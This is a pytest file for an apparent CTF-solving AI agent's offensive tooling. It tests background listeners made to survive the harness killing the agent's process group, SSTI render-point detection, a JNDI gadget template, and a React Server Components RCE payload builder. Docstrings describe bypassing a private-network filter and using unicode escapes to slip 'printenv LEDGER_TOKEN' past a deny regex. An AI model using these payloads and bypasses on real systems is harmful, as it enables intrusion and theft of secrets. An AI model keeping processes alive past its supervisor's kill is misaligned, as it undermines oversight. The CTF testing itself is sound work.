"""2026-11-10 第八轮：常驻后台服务（bgserve）+ 渲染点枚举（renderfind）。

## Federation 的真正卡点（我一开始判断错了）

我最初以为是"跨网段回连不通"。查日志后纠正：**不是网络问题**。
关键证据（3911707.json）：

- S25：`ldaps://[::ffff:10.20.0.95]:389` **成功绕过了 W04 私网过滤**
  （IPv6 映射地址写法），说明回连方向本身是通的；
- S29：但三个端口全部 `SocketTimeoutException: connect timed out`
  （不是 refused —— 说明是**没人监听**，不是被防火墙拦）；
- S30：agent 自己写下结论 `no inbound`（没有入站）；
- 3910455 S48 / 3907120 S33 / 3908398 S27：起监听器时反复出现
  `This operation was aborted`；
- 3907119 S23 直接点破：`background process doesn't survive ... need setsid`。

**根因**：`run_shell` 用 `start_new_session=True` + 超时/取消时
`os.killpg(proc.pid, SIGKILL)` —— 杀的是**整个进程组**，
`nohup` 只忽略 SIGHUP、不脱离进程组，所以后台服务一起被带走。

这一条同时打死了三道题：Federation（LDAP 回连）、Sentinel（假模型端点）、
所有 OOB 外带题。

## ColdByte 的真正卡点

不是"找不到发帖入口"那么笼统：**SSTI 验在了错误的页面**。
参考解明说「`/settings` 预览只是原样回显，真正渲染在帖子展示时」，
而 agent 在编辑页/预览页/个人页反复换语法（`{{7*7}}` → `{username}`
→ `${...}`），从没去读列表页/详情页。

## 本组测试锁什么

1. `bgserve` 起的服务必须**活过调用者被 SIGKILL**（这是全部价值）；
2. 必须**自校验**端口真的在听，不能"以为起了"；
3. `renderfind` 必须能区分 EVALUATED / REFLECTED / ESCAPED / ABSENT，
   并在"全是回显"时给出**换 sink 而不是换语法**的建议。
"""
from __future__ import annotations

import json
import subprocess
import sys
import time
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
BGSERVE = REPO / "tools" / "bgserve.py"
RENDERFIND = REPO / "tools" / "webprobe" / "renderfind.py"
sys.path.insert(0, str(REPO / "tools"))
sys.path.insert(0, str(REPO / "tools" / "webprobe"))


def _run(script: Path, *args: str, timeout: int = 120) -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, str(script), *args],
                          capture_output=True, text=True, timeout=timeout)


def _need_fuser():
    """缺 fuser 时跳过依赖「按端口杀进程」的用例（2026-12-16，test11 建议）。"""
    import pytest
    import shutil

    if shutil.which("fuser") is None:
        pytest.skip("环境缺 fuser；bgserve 的 stop/selftest 依赖它按端口杀进程")


def _need_port_stack():
    """环境端口栈不正常时跳过（沙箱里 loopback 监听/连接被限制）。

    2026-12-16 test12：`test_service_survives_caller_kill` 在缺正常端口栈的
    沙箱里 port_listening 断言失败，与产品无关。
    """
    import socket

    import pytest

    try:
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        s.listen(1)
        port = s.getsockname()[1]
        try:
            socket.create_connection(("127.0.0.1", port), timeout=2).close()
        except Exception as exc:  # noqa: BLE001
            pytest.skip(f"环境端口栈异常（loopback 监听后连不上）：{exc}")
    except OSError as exc:
        pytest.skip(f"环境端口栈异常（无法 loopback 监听）：{exc}")
    finally:
        try:
            s.close()
        except Exception:
            pass


class TestBgserveTemplates:
    def test_selftest_passes(self):
        _need_fuser()
        r = _run(BGSERVE, "--selftest", timeout=180)
        assert r.returncode == 0, r.stdout + r.stderr
        assert "全部通过" in r.stdout

    def test_all_kinds_compile(self):
        import bgserve

        for kind in bgserve.KINDS:
            tpl = bgserve._template(kind, 19998, "/tmp/x.log")
            compile(tpl, f"<{kind}>", "exec")   # 不抛即语法正确

    def test_ldap_template_has_jndi_gadget(self):
        """必须内置 BeanFactory + ELProcessor，而不是让 agent 手写。"""
        import bgserve

        tpl = bgserve._template("ldap-ref", 636, "/tmp/l.log")
        assert "org.apache.naming.factory.BeanFactory" in tpl
        assert "javax.el.ELProcessor" in tpl
        assert "forceString" in tpl

    def test_http_template_logs_headers(self):
        import bgserve

        tpl = bgserve._template("http-echo", 8000, "/tmp/h.log")
        assert "headers" in tpl and "do_POST" in tpl


class TestBgserveSurvival:
    """核心：服务必须活过调用者被 SIGKILL。"""

    def test_service_survives_caller_kill(self, tmp_path):
        _need_port_stack()
        try:
            # D-13/测试侧（2026-12-16）：--port 0 让内核分配端口，不再写死 19851
            # （残留监听器占着旧端口会假成功/串台）。
            r = subprocess.run(
                [sys.executable, str(BGSERVE), "start", "--name", "surv",
                 "--port", "0", "--kind", "http-echo",
                 "--workdir", str(tmp_path)],
                capture_output=True, text=True, timeout=90)
            info = json.loads(r.stdout[r.stdout.find("{"):])
            assert info.get("ok") is True, info
            port = int(info.get("port") or 0)
            assert port > 0, info

            # 关键：调用进程已退出，服务应仍在听
            import bgserve

            deadline = time.monotonic() + 5.0
            while time.monotonic() < deadline and not bgserve.port_listening(port):
                time.sleep(0.1)
            assert bgserve.port_listening(port) is True, "服务没活过调用"

            # 真的能收到请求，且响应体是我们这个服务
            import urllib.request

            with urllib.request.urlopen(f"http://127.0.0.1:{port}/probe", timeout=5) as resp:
                assert resp.status == 200
                body = json.loads(resp.read(200).decode("utf-8", "replace"))
            assert body.get("ok") is True and "hits" in body, body
        finally:
            _run(BGSERVE, "stop", "--name", "surv")

    def test_start_reports_verify_status(self, tmp_path):
        """start 必须返回自校验结果，不能只说"已启动"。"""
        _need_port_stack()
        r = _run(BGSERVE, "start", "--name", "v1", "--port", "0",
                 "--kind", "http-echo", "--workdir", str(tmp_path))
        try:
            info = json.loads(r.stdout[r.stdout.find("{"):])
            assert "verify" in info
            assert info["ok"] is True
            assert "连通" in info["verify"] or "监听" in info["verify"]
            assert info.get("pid")
        finally:
            _run(BGSERVE, "stop", "--name", "v1")

    def test_stop_closes_port(self, tmp_path):
        import bgserve

        r = _run(BGSERVE, "start", "--name", "s1", "--port", "0",
                 "--kind", "tcp-echo", "--workdir", str(tmp_path))
        info = json.loads(r.stdout[r.stdout.find("{"):])
        port = int(info.get("port") or 0)
        assert info.get("ok") is True and port > 0, info
        assert bgserve.port_listening(port)
        stop_out = _run(BGSERVE, "stop", "--name", "s1")
        sinfo = json.loads(stop_out.stdout[stop_out.stdout.find("{"):])
        assert sinfo.get("ok") is True, sinfo
        assert not bgserve.port_listening(port, timeout=0.8)


class TestRenderfindClassify:
    """渲染点判定：四种结局必须分清。"""

    def test_evaluated(self):
        import renderfind as R

        assert R.classify("<div>结果 49</div>", "{{7*7}}", "49") == "EVALUATED"

    def test_reflected(self):
        import renderfind as R

        assert R.classify("<div>{{7*7}}</div>", "{{7*7}}", "49") == "REFLECTED"

    def test_escaped_named_entity(self):
        import renderfind as R

        assert R.classify("<div>&#123;&#123;7*7&#125;&#125;</div>",
                          "{{7*7}}", "49") == "ESCAPED"

    def test_escaped_partial(self):
        """只转义花括号的净化器也要认出来。"""
        import renderfind as R

        assert R.classify("<div>&#123;&#123;7*7&#125;&#125;</div>",
                          "{{7*7}}", "49") == "ESCAPED"

    def test_absent(self):
        import renderfind as R

        assert R.classify("<div>其它内容</div>", "{{7*7}}", "49") == "ABSENT"

    def test_reflected_across_tags(self):
        import renderfind as R

        assert R.classify("<i>{{7</i><i>*7}}</i>", "{{7*7}}", "49") == "REFLECTED"


class TestRenderfindCrawl:
    def test_extracts_same_host_links(self):
        import renderfind as R

        body = ('<a href="/board/general">b</a>'
                '<form action="/thread/1">'
                '<a href="http://evil/x">o</a>')
        links = R.crawl_links("http://h/settings", body)
        assert "http://h/board/general" in links
        assert "http://h/thread/1" in links
        assert not any("evil" in x for x in links)


class TestRenderfindAdvice:
    """建议必须导向"换 sink"，而不是鼓励继续换语法。"""

    def test_all_reflected_advises_change_sink(self):
        import renderfind as R

        advice = R._advice({"REFLECTED": 4}, None)
        joined = " ".join(advice)
        assert "换语法不会有结果" in joined
        assert "同一假设" in joined

    def test_hit_names_the_page(self):
        import renderfind as R

        advice = R._advice({}, "http://h/thread/1")
        assert any("http://h/thread/1" in a for a in advice)


class TestRoutesRegistered:
    def test_both_in_capability_index(self):
        sys.path.insert(0, str(REPO / "backend"))
        from ctfagent.agents.capability_index import capability_index

        idx = capability_index()
        assert "tools/bgserve.py" in idx
        assert "tools/webprobe/renderfind.py" in idx

    def test_workers_see_them(self):
        sys.path.insert(0, str(REPO / "backend"))
        from ctfagent.agents.prompts import build_subagents

        j = "\n".join((c.get("prompt") or "") for c in build_subagents("flag").values())
        assert "bgserve.py" in j
        assert "renderfind.py" in j


class TestStateFileRace:
    """状态文件竞态：并行 start 不能丢记录。

    实测缺陷：修之前并行起 5 个服务，最终只记下 1 个（读-改-写非原子）。
    后果是 `list` 看不到、`prune` 清不掉 → 监听器残留占用端口。
    """

    def test_parallel_starts_all_recorded(self, tmp_path):
        import json
        import os
        import shutil
        import subprocess
        import sys as _sys

        state = os.path.expanduser("~/.ctf-agent-bgserve.json")
        backup = None
        if os.path.exists(state):
            backup = open(state, encoding="utf-8").read()
            os.remove(state)
        try:
            # D-13：--port 0，不再写死 19930..19933（残留监听器会导致假成功）
            procs = [subprocess.Popen(
                [_sys.executable, str(REPO / "tools" / "bgserve.py"), "start",
                 "--name", f"race{i}", "--port", "0",
                 "--kind", "tcp-echo", "--workdir", str(tmp_path)],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                for i in range(4)]
            for p in procs:
                p.wait(timeout=60)

            data = json.load(open(state, encoding="utf-8")) if os.path.exists(state) else {}
            assert len(data) >= 4, f"并行启动丢失记录：只记下 {sorted(data)}"
        finally:
            for i in range(4):
                subprocess.run([_sys.executable, str(REPO / "tools" / "bgserve.py"),
                                "stop", "--name", f"race{i}"],
                               capture_output=True)
            try:
                if os.path.exists(state):
                    os.remove(state)
                if backup is not None:
                    open(state, "w", encoding="utf-8").write(backup)
            except Exception:
                pass

    def test_locked_state_context_exists(self):
        import bgserve

        assert hasattr(bgserve, "locked_state")
        assert hasattr(bgserve, "safe_name")
        assert hasattr(bgserve, "safe_port")


class TestRscUnicodeEscape:
    """`rsc.py --unicode-escape`：绕「按原始字节做黑名单」的服务端。

    ATLAS（900 分）实证：普通 rsc.py 能拿到 RCE（uid=1000(node)），
    但读 `printenv LEDGER_TOKEN` 时返回 403 `{"error":"request rejected"}` ——
    服务端在 decodeReply **之前**对 Buffer 原始字节查 DENY 正则
    （token/flag/require/child_process… 全拦）。

    原理：`_prefix` 最终是 JSON 字符串，JSON 解析器会把 \\u0063 还原成 c。
    把整段写成 \\uXXXX 后，原始字节里不含任何敏感子串，解码后仍是完整 JS。
    实测同一命令：不加 = 403，加上 = 成功回显 token。
    """

    def test_esc_all_no_literal_leak(self):
        sys.path.insert(0, str(REPO / "tools" / "webprobe"))
        from rsc import esc_all

        secret = "printenv LEDGER_TOKEN"
        esc = esc_all(secret)
        # 原始字节里不能出现任何敏感子串
        for bad in ("printenv", "LEDGER", "TOKEN", "token"):
            assert bad not in esc, f"转义后仍含 {bad}"
        # 必须是 \uXXXX 形式
        assert "\\u0070" in esc or "\\u0050" in esc
        import json
        assert json.loads(esc) == secret, "转义后 JSON 解码应还原原文"

    def test_build_fields_unicode_mode_structure(self):
        sys.path.insert(0, str(REPO / "tools" / "webprobe"))
        from rsc import build_fields

        f = build_fields("a1b2c3d4", "id", unicode_escape=True)
        assert set(f) == {"0", "1", "2"}
        assert f["1"] == '"$@0"'
        assert f["2"] == "[]"
        # Flight 关键结构必须保留
        assert "$1:constructor:constructor" in f["0"]
        assert "$1:__proto__:then" in f["0"]
        assert "$Q2" in f["0"]
        # 但敏感子串不能以字面量出现
        assert "child_process" not in f["0"]
        assert "mainModule" not in f["0"]

    def test_normal_mode_still_works(self):
        """不带 flag 时行为不能变（向后兼容）。"""
        sys.path.insert(0, str(REPO / "tools" / "webprobe"))
        from rsc import build_fields
        import json

        f = build_fields("a1b2c3d4", "id")
        model = json.loads(f["0"])
        assert model["_response"]["_formData"]["get"] == "$1:constructor:constructor"
        assert "PWN::" in model["_response"]["_prefix"]

    def test_cli_flag_registered(self):
        r = subprocess.run(
            [sys.executable, str(REPO / "tools" / "webprobe" / "rsc.py"),
             "exec", "--help"],
            capture_output=True, text=True, timeout=60)
        assert "--unicode-escape" in r.stdout

    def test_route_in_capability_index(self):
        sys.path.insert(0, str(REPO / "backend"))
        from ctfagent.agents.capability_index import capability_index

        assert "--unicode-escape" in capability_index()


class TestRscDiscoverInlineScript:
    """`rsc.py discover` 必须能挖到**内联 script** 里的 Next-Action。

    ATLAS（900 分）实证：action id 直接写在页面内联 <script> 里 ——
        fetch('/', { method:'POST', headers:{ 'Next-Action':'a1b2c3d4' } })
    它是 8 位 hex、没有外链 chunk、也不在构建产物里。

    旧版 discover 只把 `createServerReference` 模式用于 HTML，其余模式
    只扫外链 JS —— 于是这道题永远报「没找到 action id」，agent 只能去
    枚举 /_next/static/ 白费时间。修复后一次命中并标注来源。
    """

    def _mod(self):
        sys.path.insert(0, str(REPO / "tools" / "webprobe"))
        import rsc
        return rsc

    def test_inline_script_extraction(self):
        rsc = self._mod()
        html = ('<script src="/a.js"></script>'
                '<script>var x=1</script>'
                '<script type="module">var y=2</script>')
        got = rsc.inline_scripts(html)
        # 外链不算内联；两个内联块按出现顺序编号
        assert got == [(1, "var x=1"), (2, "var y=2")]

    def test_finds_next_action_in_inline(self):
        rsc = self._mod()
        html = """<html><body><script>
        const r = await fetch('/', { method:'POST',
          headers:{ 'Next-Action':'a1b2c3d4' } });
        </script></body></html>"""
        ids = rsc.discover_ids(html)
        assert any(i["id"] == "a1b2c3d4" for i in ids), ids
        hit = [i for i in ids if i["id"] == "a1b2c3d4"][0]
        assert hit["source"].startswith("inline-script")
        assert hit["pattern"] == "next-action-header"

    def test_handles_double_and_single_quotes(self):
        rsc = self._mod()
        for html in (
            """<script>headers:{"Next-Action":"deadbeef"}</script>""",
            """<script>headers:{'Next-Action':'deadbeef'}</script>""",
        ):
            ids = rsc.discover_ids(html)
            assert any(i["id"] == "deadbeef" for i in ids), html

    def test_no_false_positive_on_clean_page(self):
        rsc = self._mod()
        ids = rsc.discover_ids("<html><body><p>hello</p></body></html>")
        assert ids == []

    def test_bare_40hex_not_taken_from_non_script_html(self):
        """40 位裸 hex 只扫 script 上下文，不扫整页其它位置。

        原因：构建 hash / etag 也长这样，散落在 HTML 属性或注释里时
        误报率极高。但**内联 script 是真实 Next.js 的合法位置**
        （`self.__next_f` 里就会带 action id），所以那里要扫。
        """
        rsc = self._mod()
        hex40 = "a" * 40
        # 非 script 区域：注释、属性 —— 不该命中
        for html in (
            f"<html><!-- build {hex40} --><body>x</body></html>",
            f'<html><body><div data-build="{hex40}">x</div></body></html>',
        ):
            assert rsc.discover_ids(html) == [], f"非 script 区域误报: {html[:40]}"
        # 内联 script 区域：允许命中（真实 Next.js 形态）
        # 真实 Flight 流里 action id 是「引号直接包住 40 位 hex」
        found = rsc.discover_ids(
            f'<html><script>self.__next_f.push([1,"\"{hex40}\""])</script></html>')
        assert any(i["id"] == hex40 for i in found), (
            f"内联 script 里的 40hex 应被扫到，实际 {[i['id'] for i in found]}")

    def test_specific_pattern_ranked_before_bare_hex(self):
        """同一页面里两种都有时，Next-Action 头要排在裸 hex 前面。"""
        rsc = self._mod()
        hex40 = "b" * 40
        html = (f"<script>fetch('/',{{headers:{{'Next-Action':'cafebabe'}}}});"
                f"var j='{hex40}'</script>")
        ids = rsc.discover_ids(html)
        assert ids, ids
        assert ids[0]["id"] == "cafebabe", f"首选应是 Next-Action 头，实际 {ids[0]}"


class TestRscExtractOutput:
    """回显提取要兼容多种应用形态，但不能把协议错误当输出。"""

    def _mod(self):
        sys.path.insert(0, str(REPO / "tools" / "webprobe"))
        import rsc
        return rsc

    def test_pwn_marker(self):
        rsc = self._mod()
        assert rsc.extract_output(b'{"e":"PWN::uid=0(root)"}') == "uid=0(root)"

    def test_json_error_with_out_prefix(self):
        """ATLAS 形态：{"ok":false,"error":"OUT:uid=1000(node)"}"""
        rsc = self._mod()
        body = b'{"ok":false,"error":"OUT:uid=1000(node)\\n"}'
        assert rsc.extract_output(body).strip() == "uid=1000(node)"

    def test_generic_error_field(self):
        rsc = self._mod()
        body = b'{"error":"atlas_svc_9f3c1e77b0a24d16\\n"}'
        assert "atlas_svc" in rsc.extract_output(body)

    def test_protocol_error_detected(self):
        rsc = self._mod()
        for txt in ("unknown action", "request rejected", "not found", ""):
            assert rsc._looks_like_protocol_error(txt) is True, txt

    def test_real_output_not_flagged_as_protocol(self):
        rsc = self._mod()
        for txt in ("uid=1000(node) gid=1000(node)",
                    "atlas_svc_9f3c1e77b0a24d16"):
            assert rsc._looks_like_protocol_error(txt) is False, txt

    def test_multiline_output_not_truncated(self):
        """多行回显不能被截断成第一行。

        实测缺陷：旧版用 `PWN::([^"\\\\\\r\\n]*)` 提取，
        响应体里的换行是 `\\n` 转义（反斜杠），正则遇 `\\` 即停 ——
        `printf "line1\\nline2\\nline3"` 只回显 line1，直接丢数据。
        """
        rsc = self._mod()
        body = b'{"ok":false,"error":"PWN::line1\\nline2\\nline3\\n"}'
        out = rsc.extract_output(body)
        assert out is not None
        assert "line2" in out and "line3" in out, f"多行被截断: {out!r}"
        assert not out.startswith(":"), f"残留前导冒号: {out!r}"

    def test_out_prefix_double_colon(self):
        """`OUT:` 与 `PWN::` 两种前缀都要剥干净。"""
        rsc = self._mod()
        assert rsc.extract_output(b'{"error":"OUT:uid=0\\n"}').startswith("uid=0")
        assert rsc.extract_output(b'{"error":"PWN::uid=0\\n"}').startswith("uid=0")
